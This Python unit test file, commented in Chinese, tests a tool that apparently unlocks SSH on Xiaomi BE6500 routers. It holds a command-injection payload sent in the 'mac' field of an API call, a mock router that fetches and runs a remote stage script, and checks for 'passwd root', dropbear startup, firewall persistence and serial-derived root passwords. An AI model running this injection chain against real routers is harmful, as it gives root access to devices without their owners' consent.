#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""be6500_ssh.py 的单元测试（仅使用标准库）。"""

import contextlib
import hashlib
import io
import json
import re
import sys
import tempfile
import threading
import unittest
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

import be6500_ssh as m  # noqa: E402

KEY_HEX = "0123456789abcdef0123456789abcdef"
FAKE_SN = "12345/ABCDE6789"
FAKE_STOK = "0123456789abcdef0123456789abcdef"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def init_info_payload():
    return {
        "code": 0,
        "model": "xiaomi.router.rn02",
        "displayName": "Xiaomi路由器BE6500",
        "hardware": "RN02",
        "romversion": "1.0.64",
        "id": FAKE_SN,
        "routername": "test-router",
        "newEncryptMode": 1,
        "inited": 1,
    }


class MockRouter:
    """模拟小米后台：登录页、init_info、login、set_global_enable。

    收到注入请求后会真的去本机 stage 服务取 /S/<token>，再回传一段日志，
    从而端到端地验证工具的服务端逻辑。
    """

    def __init__(self, password="secret"):
        self.password = password
        self.records = []
        self.expected_token = "TOKEN" + "A" * 20
        outer = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args):
                pass

            def _send(self, status, body=b"", ctype="application/json"):
                self.send_response(status)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def _send_json(self, obj, status=200):
                self._send(status, json.dumps(obj).encode("utf-8"))

            def do_GET(self):
                outer.records.append(("GET", self.path, b""))
                if self.path == "/cgi-bin/luci/web":
                    html = (
                        "<script>var deviceId = 'aa:bb:cc:dd:ee:ff';"
                        f"var key = 'x'; key: '{KEY_HEX}';"
                        "var newEncryptMode = parseInt('1');</script>"
                    )
                    self._send(200, html.encode("utf-8"), "text/html")
                elif self.path == "/cgi-bin/luci/api/xqsystem/init_info":
                    self._send_json(init_info_payload())
                elif "/api/misystem/status" in self.path:
                    self._send_json({"code": 0})
                else:
                    self._send(404, b"nope", "text/plain")

            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if length else b""
                outer.records.append(("POST", self.path, body))
                if self.path.endswith("/api/xqsystem/login"):
                    form = urllib.parse.parse_qs(body.decode("utf-8"))
                    expected = m.hash_login_password(
                        outer.password, KEY_HEX, form["nonce"][0], 1
                    )
                    if form.get("password", [""])[0] == expected:
                        self._send_json({"code": 0, "token": outer.expected_token})
                    else:
                        self._send_json({"code": 1, "msg": "wrong password"})
                elif "set_global_enable" in self.path:
                    outer.simulate_stage(body)
                    self._send_json({"code": 0})
                else:
                    self._send(404, b"nope", "text/plain")

        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.httpd.daemon_threads = True
        self.port = self.httpd.server_address[1]
        self._thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def simulate_stage(self, body):
        form = urllib.parse.parse_qs(body.decode("utf-8"))
        payload = form.get("mac", [""])[0]
        match = re.search(r"HTTP://([^/]+)/S/([A-Z0-9]+)", payload)
        if not match:
            return
        host, token = match.groups()
        try:
            with OPENER.open(f"http://{host}/S/{token}", timeout=5) as response:
                stage = response.read()
        except OSError:
            return
        if b"passwd root" not in stage:
            return
        log = (
            b"=== enable ssh ===\nSSH_EN=1\n"
            b"PASSWD_RC=0\nHOSTKEY_SIZE=805\n"
            b"CHECK_PERSIST=OK\n:22 LISTEN\n=== done ===\n"
        )
        request = urllib.request.Request(
            f"http://{host}/log/{token}", data=log, method="POST"
        )
        try:
            OPENER.open(request, timeout=5).read()
        except OSError:
            pass

    def __enter__(self):
        self._thread.start()
        return self

    def __exit__(self, *exc_info):
        self.httpd.shutdown()
        self.httpd.server_close()


class PasswordTests(unittest.TestCase):
    def test_new_style_sn(self):
        self.assertEqual(m.calc_password("12345/ABCDE6789"), "77c6286b")

    def test_old_style_sn(self):
        self.assertEqual(m.calc_password("1234567890"), "7c07e696")

    def test_candidates_include_both_salts(self):
        candidates = m.password_candidates("12345/ABCDE6789")
        self.assertEqual(candidates[0][1], "77c6286b")
        self.assertEqual(candidates[1][1], "e7a28199")

    def test_empty_sn_rejected(self):
        with self.assertRaises(m.Be6500Error):
            m.calc_password("  ")

    def test_login_hash_sha256(self):
        nonce = "0_aa:bb:cc:dd:ee:ff_1700000000_1234"
        expected = (
            "a578886e2caf2e3fc24b9fd15c614b16792cb80203d649001e77f1e81f322c7b"
        )
        self.assertEqual(
            m.hash_login_password("secret", KEY_HEX, nonce, 1), expected
        )

    def test_login_hash_sha1(self):
        nonce = "0_aa:bb:cc:dd:ee:ff_1700000000_1234"
        expected = "e4270f41cd4903a2f42bde212a6533f7122feba3"
        self.assertEqual(
            m.hash_login_password("secret", KEY_HEX, nonce, 0), expected
        )


class StokTests(unittest.TestCase):
    def test_plain_token(self):
        self.assertEqual(m.extract_stok(FAKE_STOK), FAKE_STOK)

    def test_full_url(self):
        url = f"http://192.168.31.1/cgi-bin/luci/;stok={FAKE_STOK}/web/home"
        self.assertEqual(m.extract_stok(url), FAKE_STOK)

    def test_invalid(self):
        for value in ("", "short", "bad token!", "中文"):
            with self.assertRaises(m.Be6500Error):
                m.extract_stok(value)


class ResponseTests(unittest.TestCase):
    def test_code_zero(self):
        self.assertEqual(m.parse_api_response(b'{"code":0}'), (0, ""))

    def test_code_and_message(self):
        self.assertEqual(
            m.parse_api_response(b'{"code":1523,"msg":"nope"}'), (1523, "nope")
        )

    def test_html(self):
        code, _ = m.parse_api_response(b"<html>login</html>")
        self.assertIsNone(code)


class GatewayTests(unittest.TestCase):
    def test_macos(self):
        text = "   gateway: 192.168.31.1\n  interface: en0\n"
        self.assertEqual(m.parse_gateway(text), "192.168.31.1")

    def test_linux(self):
        text = "default via 10.0.0.1 dev eth0 proto dhcp\n"
        self.assertEqual(m.parse_gateway(text), "10.0.0.1")

    def test_missing(self):
        self.assertIsNone(m.parse_gateway("nothing"))


class PayloadTests(unittest.TestCase):
    def test_payload_shape(self):
        payload = m.build_payload("192.168.31.100", 8000, "ABCDEF0123456789")
        lines = payload.splitlines()
        self.assertEqual(len(lines), 4)
        self.assertEqual(lines[0], "x' #")
        self.assertIn("HTTP://192.168.31.100:8000/S/ABCDEF0123456789", lines[3])
        self.assertIn("/[!0-9][!0-9][!0-9][!0-9]/", lines[3])
        self.assertTrue(lines[3].endswith("#"))
        # 除了首行的 x（会被 upper 成 X，无影响），其余均无小写字母
        self.assertEqual(payload.replace("x", "X", 1).upper(),
                         payload.replace("x", "X", 1))

    def test_encoded_body_has_no_raw_separators(self):
        payload = m.build_payload("192.168.31.100", 8000, "ABCDEF0123456789")
        encoded = urllib.parse.quote(payload, safe="")
        self.assertNotIn("&", encoded)
        self.assertNotIn(";", encoded)
        self.assertIn("%0A", encoded)

    def test_ipv6_lhost_rejected(self):
        with self.assertRaises(m.Be6500Error):
            m.build_payload("fe80::1", 8000, "ABCDEF0123456789")

    def test_lowercase_token_rejected(self):
        with self.assertRaises(m.Be6500Error):
            m.build_payload("192.168.31.100", 8000, "abcDEF0123456789")


class StageTests(unittest.TestCase):
    def test_stage_contains_commands(self):
        stage = m.build_stage("pass1234", "http://1.2.3.4:9/log/T", True)
        for needle in (
            "nvram set ssh_en=1",
            "passwd root",
            "dropbearkey -t rsa",
            "/usr/sbin/dropbear -p 22",
            "CHECK_PERSIST=OK",
            "http://1.2.3.4:9/log/T",
        ):
            self.assertIn(needle, stage)
        self.assertNotIn("@@", stage)

    def test_stage_can_skip_persistence(self):
        stage = m.build_stage("pass1234", "http://1.2.3.4:9/log/T", False)
        self.assertNotIn("CHECK_PERSIST=OK", stage)
        self.assertIn("CHECK_PERSIST=SKIPPED", stage)

    def test_quotes_password(self):
        stage = m.build_stage("p@ss'word", "http://1.2.3.4:9/log/T", False)
        self.assertIn("'p@ss'\"'\"'word'", stage)

    def test_password_newline_rejected(self):
        with self.assertRaises(m.Be6500Error):
            m.build_stage("a\nb", "http://1.2.3.4:9/log/T", False)

    def test_stage_is_valid_shell(self):
        stage = m.build_stage("pass1234", "http://1.2.3.4:9/log/T", True)
        with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False) as handle:
            handle.write(stage)
            name = handle.name
        try:
            result = __import__("subprocess").run(
                ["/bin/sh", "-n", name], capture_output=True, text=True
            )
        finally:
            Path(name).unlink(missing_ok=True)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_revert_stage(self):
        stage = m.build_revert_stage("http://1.2.3.4:9/log/T")
        self.assertIn("uci delete firewall.auto_ssh", stage)
        self.assertIn("rm -rf /data/auto_ssh", stage)


class StageServerTests(unittest.TestCase):
    def test_serves_stage_and_receives_log(self):
        server = m.StageServer("127.0.0.1", "ABC123", "#!/bin/sh\necho hi\n")
        server.start()
        try:
            with OPENER.open(
                f"http://127.0.0.1:{server.port}/S/ABC123", timeout=3
            ) as response:
                self.assertEqual(response.status, 200)
                self.assertIn(b"echo hi", response.read())

            with self.assertRaises(urllib.error.HTTPError) as ctx:
                OPENER.open(
                    f"http://127.0.0.1:{server.port}/S/WRONG", timeout=3
                )
            self.assertEqual(ctx.exception.code, 404)

            request = urllib.request.Request(
                f"http://127.0.0.1:{server.port}/log/ABC123",
                data=b"hello log",
                method="POST",
            )
            with OPENER.open(request, timeout=3) as response:
                self.assertEqual(response.status, 200)
            self.assertTrue(server.log_event.wait(2))
            self.assertEqual(server.log_body, b"hello log")
        finally:
            server.stop()

    def test_rejects_other_source_ip(self):
        server = m.StageServer("10.0.0.1", "ABC123", "#!/bin/sh\n")
        server.start()
        try:
            with self.assertRaises(urllib.error.HTTPError) as ctx:
                OPENER.open(
                    f"http://127.0.0.1:{server.port}/S/ABC123", timeout=3
                )
            self.assertEqual(ctx.exception.code, 404)
        finally:
            server.stop()


class ClientTests(unittest.TestCase):
    def test_init_and_login(self):
        with MockRouter() as router:
            client = m.MiwifiClient("127.0.0.1", http_port=router.port, timeout=3)
            device = client.init_info()
            self.assertEqual(device.sn, FAKE_SN)
            self.assertEqual(device.hardware, "RN02")
            self.assertEqual(device.encrypt_mode, 1)
            self.assertTrue(device.is_known_vulnerable())
            stok = client.login("secret")
        self.assertEqual(stok, router.expected_token)

    def test_bad_password_raises(self):
        with MockRouter() as router:
            client = m.MiwifiClient("127.0.0.1", http_port=router.port, timeout=3)
            with self.assertRaises(m.AuthError):
                client.login("wrong")
        logins = [r for r in router.records if r[1].endswith("/login")]
        self.assertEqual(len(logins), 1)

    def test_inject_body(self):
        with MockRouter() as router:
            client = m.MiwifiClient("127.0.0.1", http_port=router.port, timeout=3)
            payload = m.build_payload("127.0.0.1", 9, "ABCDEF0123456789")
            client.inject(payload, FAKE_STOK)
            posts = [
                r for r in router.records
                if "set_global_enable" in r[1] and r[0] == "POST"
            ]
        self.assertEqual(len(posts), 1)
        form = urllib.parse.parse_qs(posts[0][2].decode("utf-8"))
        self.assertEqual(form["mac"][0], payload)
        self.assertEqual(form["enable"], ["1"])
        self.assertIn(f"stok={FAKE_STOK}", posts[0][1])

    def test_stok_error(self):
        with MockRouter() as router:
            client = m.MiwifiClient("127.0.0.1", http_port=router.port, timeout=3)
            with mock.patch.object(
                client, "_fetch", return_value=(200, b'{"code":401}')
            ):
                with self.assertRaises(m.StokError):
                    client.inject("x", FAKE_STOK)


class CliTests(unittest.TestCase):
    def test_check_mode(self):
        buffer = io.StringIO()
        with MockRouter() as router, contextlib.redirect_stdout(buffer):
            code = m.main(
                [
                    "--check",
                    "--ip", "127.0.0.1",
                    "--http-port", str(router.port),
                    "--stok", FAKE_STOK,
                ]
            )
        output = buffer.getvalue()
        self.assertEqual(code, 0)
        self.assertIn("BE6500", output)
        self.assertIn(m.calc_password(FAKE_SN), output)
        self.assertIn("STOK：有效", output)

    def test_end_to_end_unlock(self):
        buffer = io.StringIO()
        with MockRouter() as router, contextlib.redirect_stdout(buffer), mock.patch.object(
            m, "tcp_port_open", return_value=False
        ):
            code = m.main(
                [
                    "--ip", "127.0.0.1",
                    "--http-port", str(router.port),
                    "--password", "secret",
                    "--lhost", "127.0.0.1",
                    "--yes",
                    "--no-verify",
                    "--wait", "5",
                ]
            )
        output = buffer.getvalue()
        self.assertEqual(code, 0, output)
        self.assertIn("SSH 登录信息", output)
        self.assertIn(m.calc_password(FAKE_SN), output)
        self.assertIn("SSH_EN=1", output)
        self.assertIn("ssh -o HostKeyAlgorithms=+ssh-rsa root@127.0.0.1", output)
        posts = [r for r in router.records if "set_global_enable" in r[1]]
        self.assertEqual(len(posts), 1)

    def test_dry_run_sends_no_modification(self):
        buffer = io.StringIO()
        with MockRouter() as router, contextlib.redirect_stdout(buffer):
            code = m.main(
                [
                    "--ip", "127.0.0.1",
                    "--http-port", str(router.port),
                    "--dry-run",
                    "--lhost", "127.0.0.1",
                    "--ssh-password", "pass1234",
                ]
            )
        output = buffer.getvalue()
        self.assertEqual(code, 0)
        self.assertIn("DRY-RUN", output)
        self.assertIn("HTTP://127.0.0.1:", output)
        self.assertEqual(
            [r for r in router.records if r[0] == "POST"], []
        )

    def test_password_only_offline(self):
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            code = m.main(["--password-only", "--sn", "12345/ABCDE6789"])
        self.assertEqual(code, 0)
        self.assertEqual(buffer.getvalue().strip(), "77c6286b")


if __name__ == "__main__":
    unittest.main()
